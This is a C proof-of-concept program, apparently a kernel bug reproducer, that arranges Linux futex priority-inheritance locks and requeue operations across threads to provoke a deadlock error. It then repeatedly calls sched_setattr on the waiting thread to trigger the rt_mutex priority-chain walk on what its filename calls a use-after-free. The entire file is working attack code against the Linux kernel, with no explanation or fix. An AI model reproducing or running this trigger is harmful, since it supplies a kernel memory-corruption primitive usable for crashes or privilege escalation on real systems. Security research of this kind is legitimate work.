/* uaf30_test.c — EDEADLK 后用 sched_setattr 触发 rt_mutex_adjust_prio 链 */
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <stdint.h>
#include <sched.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <linux/futex.h>
#include <time.h>

static volatile uint32_t *f_target,*f_wait,*f_chain,*f_hold;
static volatile int waiter_ready, owner_started, waiter_waiting, done_edeadlk;
static volatile int waiter_tid;

static long fop(volatile uint32_t *u,int op,uint32_t val,void*to,void*u2,uint32_t v3){
  return syscall(SYS_futex,u,op,val,to,u2,v3);
}
struct sched_attr_k { uint32_t size, sched_policy; uint64_t sched_flags; int32_t sched_nice; uint32_t sched_priority; uint64_t sched_runtime, sched_deadline, sched_period; };

static void *waiter_thread(void *x){
  (void)x;
  waiter_tid = gettid();
  fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  waiter_ready=1;
  while(!owner_started) usleep(1000);
  struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); ts.tv_sec+=3;
  waiter_waiting=1;
  long w=fop(f_wait,FUTEX_WAIT_REQUEUE_PI,0,&ts,(void*)f_target,0);
  printf("W: wait ret=%ld errno=%d tid=%d\n",w,errno,gettid());
  while(!done_edeadlk) usleep(1000);
  printf("W: staying alive for sched_setattr\n"); fflush(stdout);
  while(1) usleep(1000);
  return NULL;
}
static void *owner_thread(void *x){
  (void)x;
  fop(f_target,FUTEX_LOCK_PI,0,NULL,NULL,0);
  while(!waiter_ready) usleep(1000);
  owner_started=1;
  long lch=fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  printf("O: chain ret=%ld\n",lch);
  return NULL;
}
int main(void){
  f_target=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_wait  =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_chain =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_hold  =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  *f_target=0;*f_wait=0;*f_chain=0;*f_hold=0;
  pthread_t tw,to;
  pthread_create(&tw,NULL,waiter_thread,NULL);
  pthread_create(&to,NULL,owner_thread,NULL);
  while(!waiter_waiting||!owner_started) usleep(1000);
  usleep(100000);
  long r=fop(f_wait,FUTEX_CMP_REQUEUE_PI,1,(void*)1,(void*)f_target,0);
  printf("REQUEUE ret=%ld errno=%d\n",r,errno); fflush(stdout);
  done_edeadlk=1;
  sleep(1);
  struct sched_attr_k at; 
  for(int i=0;i<200;i++){
    memset(&at,0,sizeof at); at.size=sizeof at; at.sched_policy=SCHED_BATCH;
    at.sched_nice = (i%2)? -5 : 5;
    errno=0;
    long sr=syscall(SYS_sched_setattr, waiter_tid, &at, 0);
    if(i<3) printf("sched_setattr[%d] ret=%ld errno=%d\n",i,sr,errno);
  }
  printf("done\n"); fflush(stdout);
  sleep(3);
  return 0;
}
